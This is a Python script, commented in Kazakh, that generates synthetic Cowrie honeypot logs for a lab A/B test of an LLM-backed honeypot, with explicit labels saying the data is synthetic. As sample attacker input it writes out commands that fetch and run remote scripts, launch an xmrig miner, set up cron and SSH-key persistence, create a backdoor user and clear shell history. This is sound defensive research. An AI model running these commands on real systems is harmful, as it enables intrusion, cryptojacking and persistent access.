"""
СИНТЕТИКАЛЫҚ Cowrie-форматты лог генераторы (лабораториялық тест үшін).

ЕСКЕРТУ: бұл НАҚТЫ шабуыл деректері емес. Файл аты, БД-дағы data_source='synthetic'
және есеп осыны анық көрсетуі керек.

--llm-effect (әдепкі 0.0): B тобында (Cowrie+LLM) сессияның ұзаруы ықтималдығы.
0.0 = LLM әсері жоқ деген нөлдік гипотеза. Нөлден өзге мән = симуляция ЖОРАМАЛЫ,
оны эксперимент нәтижесі деп көрсетуге болмайды.
"""
import argparse
import json
import random
import string
from datetime import datetime, timedelta, timezone

from . import config

ARCH_WEIGHTS = {
    "bruteforce": 0.30, "recon": 0.20, "miner": 0.15,
    "iot_bot": 0.15, "persistence": 0.08, "checker": 0.12,
}
USERS = ["root", "admin", "ubuntu", "pi", "user", "oracle", "test", "postgres", "ubnt"]
PASSWORDS = ["123456", "admin", "password", "root", "12345", "raspberry", "ubnt",
             "qwerty", "toor", "1234", "test", "changeme", "default"]
RECON_CMDS = ["uname -a", "cat /proc/cpuinfo", "free -m", "lscpu", "whoami", "id", "w",
              "ps aux", "ls -la", "ifconfig", "netstat -an", "df -h", "cat /etc/passwd",
              "uptime", "hostname", "cat /etc/os-release", "ip a", "nproc", "last", "env"]
CHECK_CMDS = [r'echo -e "\x6F\x6B"', "uname -a", "echo test", "cat /proc/version", "whoami"]
UNKNOWN_PROBES = ["psql --version", "crontab -l", "docker ps", "python3 --version",
                  "git --version", "systemctl status ssh", "lsb_release -a"]


def rnd_hex(n):
    return "".join(random.choices("0123456789abcdef", k=n))


def rnd_ip():
    # документациялық диапазондар (RFC 5737), нақты адрестер емес
    base = random.choice(["203.0.113", "198.51.100", "192.0.2"])
    return f"{base}.{random.randint(1, 254)}"


def rnd_key():
    body = "".join(random.choices(string.ascii_letters + string.digits + "+/", k=200))
    return f"ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB{body}== bot"


def commands_for(arch):
    if arch == "bruteforce":
        return []
    if arch == "checker":
        return random.sample(CHECK_CMDS, random.randint(1, 2))
    if arch == "recon":
        return random.sample(RECON_CMDS, random.randint(4, 9))
    if arch == "miner":
        name = rnd_hex(6)
        host = rnd_ip()
        cmds = ["cd /tmp || cd /var/run || cd /mnt",
                random.choice([f"wget http://{host}/{name}.sh -O .x.sh",
                               f"curl -O http://{host}/{name}.sh"]),
                "chmod +x .x.sh", "./.x.sh",
                f"nohup ./xmrig -o stratum+tcp://pool.example.org:3333 -u {rnd_hex(32)} &",
                '(crontab -l; echo "*/10 * * * * /tmp/.x.sh") | crontab -',
                "pkill -f minerd; killall xmrig"]
        if random.random() < 0.6:
            cmds += ["rm -rf /tmp/.x.sh", "history -c"]
        if random.random() < 0.5:
            cmds.insert(1, random.choice(["nproc", "lscpu", "cat /proc/cpuinfo"]))
        return cmds
    if arch == "iot_bot":
        host = rnd_ip()
        cmds = ["enable", "system", "shell", "sh", "/bin/busybox ECCHI",
                "cat /proc/mounts; /bin/busybox ECCHI",
                f"tftp -g -r bot.arm {host}"]
        if random.random() < 0.7:
            cmds += [f"wget http://{host}/bins/bot.mips", "chmod 777 bot.mips", "./bot.mips"]
        return cmds
    if arch == "persistence":
        cmds = ["cd ~; rm -rf .ssh; mkdir .ssh",
                f'echo "{rnd_key()}" >> .ssh/authorized_keys',
                "chmod -R go= ~/.ssh", "uname -a", "cat /proc/cpuinfo | grep name | wc -l"]
        if random.random() < 0.4:
            cmds.append("useradd -m svc && echo svc:Passw0rd | chpasswd")
        return cmds
    raise ValueError(arch)


def ts(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + f"{random.randint(0, 999999):06d}Z"


def generate(n_sessions=700, days=14, llm_effect=0.0, seed=config.SEED):
    random.seed(seed)
    start = datetime(2026, 11, 14, tzinfo=timezone.utc)
    ip_pool = [rnd_ip() for _ in range(max(40, n_sessions // 6))]
    archs, weights = zip(*ARCH_WEIGHTS.items())
    events = []
    for _ in range(n_sessions):
        sid = rnd_hex(12)
        arch = random.choices(archs, weights)[0]
        group = random.choice(["A", "B"])
        t = start + timedelta(seconds=random.randint(0, days * 86400))
        ip = random.choice(ip_pool)
        base = {"session": sid, "src_ip": ip, "sensor": "synthetic-lab"}
        events.append({**base, "eventid": "cowrie.session.connect", "timestamp": ts(t),
                       "ab_group": group, "synthetic": True, "archetype": arch})
        events.append({**base, "eventid": "cowrie.client.version", "timestamp": ts(t),
                       "version": "SSH-2.0-libssh_0.9.6"})
        n_fail = random.randint(5, 30) if arch == "bruteforce" else random.randint(0, 3)
        for _ in range(n_fail):
            t += timedelta(seconds=random.uniform(0.5, 3))
            events.append({**base, "eventid": "cowrie.login.failed", "timestamp": ts(t),
                           "username": random.choice(USERS), "password": random.choice(PASSWORDS)})
        success = not (arch == "bruteforce" and random.random() < 0.7)
        cmds = commands_for(arch)
        if success:
            t += timedelta(seconds=random.uniform(0.5, 3))
            events.append({**base, "eventid": "cowrie.login.success", "timestamp": ts(t),
                           "username": random.choice(USERS), "password": random.choice(PASSWORDS)})
            if group == "B" and llm_effect > 0 and arch != "bruteforce" and random.random() < llm_effect:
                cmds = cmds + random.sample(UNKNOWN_PROBES + RECON_CMDS, random.randint(1, 4))
            for c in cmds:
                t += timedelta(seconds=random.uniform(1, 8))
                events.append({**base, "eventid": "cowrie.command.input", "timestamp": ts(t), "input": c})
                if c.startswith(("wget", "curl")) and "http" in c:
                    url = c.split("http", 1)[1].split()[0]
                    events.append({**base, "eventid": "cowrie.session.file_download", "timestamp": ts(t),
                                   "url": "http" + url, "shasum": rnd_hex(64)})
        t += timedelta(seconds=random.uniform(0.5, 5))
        dur = (t - datetime.strptime(next(e for e in events[::-1] if e["session"] == sid
                                          and e["eventid"] == "cowrie.session.connect")["timestamp"],
                                     "%Y-%m-%dT%H:%M:%S.%fZ").replace(tzinfo=timezone.utc)).total_seconds()
        events.append({**base, "eventid": "cowrie.session.closed", "timestamp": ts(t), "duration": round(dur, 2)})
    events.sort(key=lambda e: e["timestamp"])
    return events


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--n", type=int, default=700)
    ap.add_argument("--days", type=int, default=14)
    ap.add_argument("--llm-effect", type=float, default=0.0)
    a = ap.parse_args()
    config.ensure_dirs()
    out = config.DATA_RAW / "SYNTHETIC_cowrie.json"
    ev = generate(a.n, a.days, a.llm_effect)
    with open(out, "w", encoding="utf-8") as f:
        for e in ev:
            f.write(json.dumps(e, ensure_ascii=False) + "\n")
    print(f"[synthetic] {a.n} сессия, {len(ev)} оқиға -> {out}  (llm_effect={a.llm_effect})")


if __name__ == "__main__":
    main()
